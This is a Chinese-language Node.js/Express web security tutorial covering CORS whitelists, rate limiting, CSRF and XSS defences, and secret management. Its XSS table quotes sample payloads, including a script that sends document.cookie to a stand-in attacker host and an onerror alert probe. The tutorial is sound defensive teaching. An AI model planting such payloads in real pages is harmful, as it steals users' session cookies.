# Web 安全防護與敏感資訊

> 範例以 ES Modules 撰寫，並以 Node.js v24.15.0 實測；CommonJS 專案請把範例存成 `.mjs` 執行。
>
> **資安底線**：密碼學演算法與 Token 驗證很容易寫出隱蔽漏洞。教學示範可以手動拆解原理，正式上線請務必使用經過長期審計的成熟套件，不要自己發明加密演算法。

## CORS

### 先搞懂什麼是「同源（Same-Origin）」

在瀏覽器的眼中，**Origin（來源）** 由三項組成：**通訊協定（Protocol）＋ 網域名稱（Host）＋ 連接埠（Port）**。三者只要有任何一項不同，就算**跨來源（Cross-Origin）**：

| 基準網址：`https://shop.example.com:443/products` | 是否同源？ | 原因 |
| :--- | :---: | :--- |
| `https://shop.example.com/cart` | 同源 | 協定、網域、Port（HTTPS 預設 443）皆相同，僅路徑不同 |
| `http://shop.example.com/products` | **跨來源** | 協定不同（`http` vs `https`） |
| `https://api.example.com/products` | **跨來源** | 子網域不同（`api` vs `shop`） |
| `https://shop.example.com:8080/products` | **跨來源** | 連接埠不同（`8080` vs `443`） |

### 為什麼瀏覽器會擋跨來源請求？

基於瀏覽器的**同源政策（SOP, Same-Origin Policy）**，網頁前端的 JavaScript 預設**不能讀取不同來源的回應內容**，以防惡意網站偷讀你在銀行或信箱的資料。

**CORS（Cross-Origin Resource Sharing）** 就是讓**後端伺服器透過 HTTP Response Header 明確宣告「我允許哪幾個前端網站讀取我的回應」**。

```mermaid
flowchart TD
    REQ["前端 fetch 跨來源 API"] --> CHECK{"是否為簡單請求？"}
    CHECK -- "是 (例如單純 GET / POST)" --> SEND["直接發出請求"]
    CHECK -- "否 (例如帶 JSON Header / Authorization / PUT / DELETE)" --> PRE["瀏覽器先送 OPTIONS 預檢請求 (Preflight)"]
    PRE --> ALLOW{"伺服器回應允許的 Origin / Methods / Headers？"}
    ALLOW -- 否 --> BLOCK["瀏覽器直接阻擋，不送出實際請求"]
    ALLOW -- 是 --> SEND
    SEND --> RESP{"回應含合法 Access-Control-Allow-Origin？"}
    RESP -- 是 --> OK["前端 JS 成功讀到資料"]
    RESP -- 否 --> ERR["瀏覽器隱藏回應並報 CORS Error"]
```

> **極重要的觀念誤區：CORS 不是你的 API 資安門禁！**
> **CORS 只是「瀏覽器」遵守的規則！** `curl`、Postman、Python 腳本或駭客的伺服器**完全不會理會 CORS**，一樣能直接打你的 API。所以真正保護資料的還是**身分驗證、授權與 Rate Limiting**，絕不能以為「我有設 CORS 白名單就安全了」。

### Express 實戰：`cors` 套件正確設定

安裝：

```bash
npm install cors
```

```javascript
import express from 'express';
import cors from 'cors';

const app = express();

// 明確定義允許的前端來源白名單（建議從環境變數讀取）
const allowedOrigins = new Set([
  'https://app.example.com',
  ...(process.env.NODE_ENV !== 'production' ? ['http://localhost:5173'] : []),
]);

app.use(
  cors({
    origin(origin, callback) {
      // 允許沒有 Origin header 的請求（例如同源請求、curl、後端對後端呼叫）
      if (!origin || allowedOrigins.has(origin)) {
        return callback(null, true);
      }
      // 不回傳 Access-Control-Allow-Origin Header，由瀏覽器依法阻擋；
      // 避免使用 callback(new Error(...)) 讓外部爬蟲或任意 Origin 觸發大量 HTTP 500 告警
      return callback(null, false);
    },
    credentials: true, // 需要讓前端帶 Cookie 或認證資訊時才開啟
    methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization'],
  })
);
```

> **提示**：若業務確實要針對不允許的 Origin 主動回傳 JSON **`403`**（而非僅不加 CORS Header），請傳入帶有自訂 `statusCode = 403` 的錯誤物件給 `callback(err)`，並搭配 Express 集中式錯誤處理器讀取 `err.statusCode`，避免被預設錯誤處理誤回 `500`。

> **CORS 常見地雷**：
> - 當需要攜帶 Cookie（`credentials: true`）時，**`origin` 絕對不能設成 `'*'`**（瀏覽器規格明確禁止）。
> - 更**絕對不能**為了省事寫 `origin: true`（無條件反射任何 `req.headers.origin`）搭配 `credentials: true`——這等於對全世界的惡意網站大門敞開，允許它們帶著使用者的登入憑證讀取私密 API！

## Rate Limiting

如果登入介面 `/api/auth/login` 完全不限制請求次數，攻擊者可以寫一支腳本每秒送出數百次密碼猜測（**暴力破解 Brute-force** 或拿外洩帳密清單撞庫 **Credential Stuffing**），或瘋狂發送簡訊驗證碼消耗你的雲端帳單！

**實務分層策略**：
- **全站一般 API 限流**：較寬鬆（例如每 15 分鐘 100–300 次）。
- **敏感端點嚴格限流**（`/login`、`/register`、`/forgot-password`）：嚴格許多（例如每 15 分鐘 5–10 次）。

### Express 實戰：`express-rate-limit`

安裝：

```bash
npm install express-rate-limit
```

```javascript
import express from 'express';
import { rateLimit } from 'express-rate-limit';

const app = express();

// ⚠️ 若部署在反向代理（Nginx / Cloudflare / AWS ALB）後面，一定要設定 trust proxy，
//    否則所有使用者的 req.ip 都會變成代理伺服器的 IP，導致一人被鎖、全站遭殃！
if (process.env.NODE_ENV === 'production') {
  app.set('trust proxy', 1);
}

// 1. 全站一般 API 限流
const apiLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,   // 15 分鐘視窗
  limit: 100,                 // 每個 IP 最多 100 次請求（新版建議用 limit 取代舊版 max）
  standardHeaders: 'draft-8', // 回傳標準化 RateLimit header
  legacyHeaders: false,       // 停用舊式 X-RateLimit-* header
  message: { error: '請求過於頻繁，請稍後再試' },
});

// 2. 登入等敏感端點專屬的嚴格限流
const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 10,                  // 每 15 分鐘最多嘗試 10 次
  skipSuccessfulRequests: true, // 成功登入不扣「登入限流」的額度，降低共用公司 IP 的員工被誤鎖的機會
  standardHeaders: 'draft-8',
  legacyHeaders: false,
  message: { error: '登入嘗試次數過多，請 15 分鐘後再試' },
});

app.use('/api/', apiLimiter);
app.post('/api/auth/login', authLimiter, (req, res) => {
  res.json({ ok: true });
});
```

> **兩層限流會疊加計算**：`skipSuccessfulRequests` 只影響 `authLimiter`。登入路由也在 `/api/` 底下，所以成功登入仍會扣 `apiLimiter` 的額度：同一 IP 在 15 分鐘內的第 101 次 API 請求，即使是成功登入也會收到 `429`。若使用者常共用同一個 IP（公司、學校），請調高 `apiLimiter` 的 `limit`，或用 `keyGenerator` 讓已登入的請求改以使用者 ID 計數。

> **多台伺服器上線提醒**：`express-rate-limit` 預設將計數器放在單機記憶體中；如果你開了多台容器或多個 Node.js 行程，需改用共用儲存（例如 Redis 的 `rate-limit-redis`）。此外，實務上針對登入防撞庫也可結合「IP ＋ 帳號 Email」雙維度限制。

### 多台伺服器：把限流計數改存到 Redis

安裝（`redis-client.js` 沿用 [Session + Cookie](#/languages/node/security/session-jwt) 的寫法）：

```bash
npm install redis rate-limit-redis
```

```javascript
import { RedisStore } from 'rate-limit-redis';
import { redisClient } from './redis-client.js';

const createStore = (prefix) =>
  new RedisStore({
    prefix,
    sendCommand: (...args) => redisClient.sendCommand(args),
  });

const apiLimiter = rateLimit({
  store: createStore('rl:api:'),
  // windowMs、limit 等其他選項維持前面的設定
});

const authLimiter = rateLimit({
  store: createStore('rl:auth:'), // ⚠️ 每個限流器都要用不同的 prefix
  // windowMs、limit、skipSuccessfulRequests 等其他選項維持前面的設定
});
```

> **⚠️ 為什麼 `prefix` 不能相同？** 兩個限流器若都用預設的 `rl:`，次數會加到同一個計數器。實測登入失敗 5 次就會被鎖（原本設定 10 次），連正常登入也可能被擋。

> **Redis 斷線時**：限流器預設會讓請求回 `500`。若一般 API 希望此時仍能使用，可在 `apiLimiter` 加上 `passOnStoreError: true`（斷線期間不限流）；登入端點則建議維持預設，避免攻擊者趁機無限次嘗試密碼。

## CSRF

**CSRF（Cross-Site Request Forgery）** 的攻擊原理非常狡猾：利用「**瀏覽器會自動在請求中附帶 Cookie**」這個特性，誘騙已經登入的受害者瀏覽惡意網站，讓惡意網頁在背後**借用受害者的瀏覽器與 Cookie** 向真正的網站送出操作請求（例如轉帳、改信箱、刪帳號）！

```mermaid
sequenceDiagram
    participant U as 受害者瀏覽器
    participant Bank as 正常網站 (bank.example.com)
    participant Evil as 惡意網站 (evil.example.net)

    U->>Bank: 1. 正常登入，取得 Session Cookie
    U->>Evil: 2. 不小心點開釣魚連結
    Evil-->>U: 3. 回傳隱藏表單 (自動 POST bank.example.com/transfer)
    U->>Bank: 4. 瀏覽器自動帶上合法的 Session Cookie 送出轉帳！
    Note over Bank: 若沒有 CSRF 防護，銀行分不出這不是本人點的！
```

### 哪些驗證方式要防 CSRF？

- **Cookie 驗證（包含 Session + Cookie，或把 JWT 放在 Cookie）**：**必須防禦 CSRF！**
- **純 `Authorization: Bearer <token>` Header 驗證**：瀏覽器**不會**在跨站表單或請求中自動帶上自訂 Header，因此天生免疫傳統 CSRF（但要注意 Token 若放 `localStorage` 會面臨 XSS 風險）。

### 4 層標準 CSRF 防禦措施

1. **設定 `SameSite=Lax`（或 `Strict`）Cookie**：現代瀏覽器的第一道強效防線。`Lax` 會阻止跨站 `POST` 表單與背景請求自動攜帶 Cookie。
2. **驗證 `Origin` / `Referer` 與 `Sec-Fetch-Site` Header**：對狀態變更的請求檢查來源是否為自家網站（`Sec-Fetch-Site` 僅允許 `same-origin` 或 `same-site`）。
3. **Anti-CSRF Token**：對於高風險操作（如金流、改密碼、或必須使用 `SameSite=None` 的跨站場景），採用 Synchronizer Token（將隨機 Token 存於 Session 並由前端隨表單／自訂 Header 如 `X-CSRF-Token` 送回比對）或 Double Submit Cookie 模式（搭配 HMAC 簽章強化）。
4. **絕不使用 `GET` 執行狀態變更操作**：例如刪除文章必須用 `DELETE` 或 `POST`，絕不能寫成 `GET /api/posts/delete?id=5`——否則攻擊者在文章插一張 `<img src="https://...">` 就能觸發！

## XSS

**XSS（Cross-Site Scripting）** 是指攻擊者成功把惡意的 JavaScript 程式碼注入到你的網頁裡，讓**其他無辜使用者的瀏覽器執行這段程式碼**！

一旦發生 XSS，攻擊者幾乎能以受害者身分做任何事：
- 如果 Token 存在 `localStorage` 或沒設 `HttpOnly` 的 Cookie → 直接偷走送回攻擊者伺服器。
- 就算有設 `HttpOnly` → 惡意腳本依然能直接代替受害者呼叫你的 API（例如改密碼、寄發釣魚訊息、竄改畫面誘導輸入信用卡）！

### 三種常見 XSS 類型

| 類型 | 攻擊如何發生？ | 常見範例 |
| :--- | :--- | :--- |
| **儲存型（Stored XSS）** | 惡意腳本被**存進資料庫**，每個瀏覽該頁面的使用者都會中招 | 留言板存入 `<script>fetch('https://evil.test/?c='+document.cookie)</script>` |
| **反射型（Reflected XSS）** | 惡意腳本放在 **URL 參數**中，伺服器未經跳脫直接放回 HTML | 誘導點擊 `/search?q=<img src=x onerror=alert(1)>` |
| **DOM 型（DOM-based XSS）** | 後端沒事，是**前端 JS** 直接把未處理的資料塞進 DOM | 使用 `element.innerHTML = location.hash` |

### 4 層標準 XSS 防禦措施

1. **輸出跳脫（Contextual Output Encoding / Escaping）**：
   將 `<`、`>`、`&`、`"`、`'` 轉義成 HTML 實體（例如 `&lt;script&gt;`），讓瀏覽器把它當成「純文字」而非可執行程式。
   - 現代前端框架（React、Vue）預設會自動跳脫，但要高度警惕逃生門：`dangerouslySetInnerHTML`、`v-html`、`innerHTML`、以及後端樣板引擎 EJS 的 `<%- ... %>`（應使用自動跳脫的 `<%= ... %>`）。
2. **輸入驗證與 HTML 淨化（Sanitization）**：
   使用驗證套件（如 `zod`）檢查型別、長度與格式。若產品真的需要允許使用者輸入富文本 HTML（如部落格編輯器），務必在輸出或儲存前用白名單淨化套件（如 `sanitize-html` 或前端 `DOMPurify`）過濾掉 `<script>`、`onerror`、`javascript:` 連結等危險標籤與屬性。
3. **Cookie 加上 `HttpOnly`**：
   就算不幸出現 XSS 漏洞，至少阻止惡意腳本直接透過 `document.cookie` 讀走憑證。
4. **使用 `helmet` 設定安全 HTTP 回應標頭（含 CSP）**：
   `helmet` 會幫 Express 自動加上多種業界標準安全標頭，其中最重要的 **CSP（Content-Security-Policy）** 可以限制網頁「只准執行來自自家網域或指定來源的腳本」，大幅限縮 XSS 爆炸半徑！

```bash
npm install helmet
```

```javascript
import express from 'express';
import helmet from 'helmet';

const app = express();

// 建議放在所有路由之前，加上標準安全 HTTP Headers
// （如 Content-Security-Policy、X-Content-Type-Options: nosniff、Strict-Transport-Security 等）
app.use(helmet());
```

> **小提醒**：如果你提供的是純 JSON API 伺服器（不回傳 HTML 頁面），依然建議掛載 `helmet()`（如隱藏 `X-Powered-By: Express`、加上 `X-Content-Type-Options: nosniff`）；若有回傳前端頁面，再依實際靜態資源網域微調 CSP 規則。

## 環境變數與金鑰

### 絕對禁止的行為

- 把資料庫密碼、`JWT_SECRET`、`SESSION_SECRET`、第三方 API Key **直接寫死在 `.js` 程式碼裡**。
- 把含有真實密碼的 **`.env` 檔案提交（Commit）到 Git**（就算事後刪掉，Git 歷史紀錄裡依然找得到，必須立即**輪換／作廢**該組金鑰！）。
- 使用弱密碼當成 fallback，例如 `const secret = process.env.JWT_SECRET || 'my-secret';`——一旦忘記設環境變數，攻擊者直接用 `'my-secret'` 偽造管理員 JWT！

### 團隊標準做法：`.env` + `.env.example` + `.gitignore`

**1. `.gitignore`**（確保真實機密永不上傳）

```gitignore
node_modules/
.env
.env.*
!.env.example
```

**2. `.env.example`**（上傳到 Git，告訴隊友需要填哪些欄位，**絕不填真實密碼**）

```env
NODE_ENV=development
PORT=3000
DATABASE_URL=postgres://user:password@localhost:5432/mydb
SESSION_SECRET=replace-with-64-byte-hex-random-secret
JWT_SECRET=replace-with-64-byte-hex-random-secret
ALLOWED_ORIGINS=http://localhost:5173
```

**3. 用 Node.js 產生高強度隨機金鑰**（別自己用鍵盤亂打！）

```bash
node -e "console.log(require('node:crypto').randomBytes(64).toString('hex'))"
```

（會產生 128 個十六進位字元，代表 512 bits 的密碼學隨機熵，非常適合當作 `JWT_SECRET` 或 `SESSION_SECRET`。）

### 在 Node.js 中載入 `.env`（傳統 `dotenv` vs 原生支援）

- **方式 A：使用 Node.js 原生支援（推薦，免裝套件；Node.js 24 已穩定）**
  - 版本差異：`--env-file=.env` 自 **`v20.6.0`** 引入、`process.loadEnvFile()` 自 **`v20.12.0` / `v21.7.0`** 引入、`--env-file-if-exists=.env` 自 **`v20.19.0` / `v22.9.0`** 引入。
  ```bash
  # 直接在啟動指令載入 .env
  node --env-file=.env src/server.js

  # 若檔案可能不存在（例如正式雲端環境改由平台注入環境變數），加上 -if-exists 避免報錯
  node --env-file-if-exists=.env src/server.js
  ```
  也可以在程式碼最頂端呼叫 `process.loadEnvFile('.env')`。但要特別注意：**若 `.env` 檔案不存在（例如雲端正式環境改由平台注入環境變數），`process.loadEnvFile('.env')` 會直接拋出 `ENOENT` 導致啟動崩潰！** 實務上應先檢查檔案存在／捕捉 `err.code === 'ENOENT'`，或優先使用 CLI 的 `--env-file-if-exists=.env`。

- **方式 B：使用經典套件 `dotenv`**（相容所有舊版 Node.js）
  ```bash
  npm install dotenv
  ```
  ```javascript
  // 必須放在程式進入點的最第一行！
  import 'dotenv/config';
  ```

### 啟動時「快速失敗（Fail-Fast）」驗證

在伺服器啟動前立刻檢查所有必要環境變數是否齊全且達標，缺任何一個就直接報錯終止，絕不帶病上線：

```javascript
// src/config/env.js
const REQUIRED_VARS = ['DATABASE_URL', 'SESSION_SECRET', 'JWT_SECRET'];

for (const key of REQUIRED_VARS) {
  if (!process.env[key]) {
    throw new Error(`啟動失敗：缺少必要的環境變數 ${key}`);
  }
}

// 假設使用 crypto.randomBytes(32).toString('hex') 產生 64 字元 hex 金鑰（32 bytes / 256 bits）
// 注意：UTF-8 字串長度不等於 Hex 位元組數！32 個 hex 字元僅有 16 bytes（128 bits），
// 低於 HS256 / RFC 7518 §3.2 建議的 32 bytes（256 bits）最低強度。
if (process.env.JWT_SECRET.length < 64) {
  throw new Error('啟動失敗：JWT_SECRET（hex 格式）長度至少需 64 字元（32 bytes / 256 bits）');
}

export const env = {
  nodeEnv: process.env.NODE_ENV ?? 'development',
  port: Number(process.env.PORT ?? 3000),
  databaseUrl: process.env.DATABASE_URL,
  sessionSecret: process.env.SESSION_SECRET,
  jwtSecret: process.env.JWT_SECRET,
};
```

> **重要觀念**：**`.env` 只是本機開發方便的管理工具，並不會加密你的檔案！** 正式部署到雲端平台（AWS、GCP、Render、Railway、Fly.io、Kubernetes 等）時，應該透過平台提供的 **Secrets Manager / 環境變數設定介面** 注入機密，並定期輪換（Rotate）金鑰，不要把 `.env` 檔案直接上傳或打包進 Docker Image。
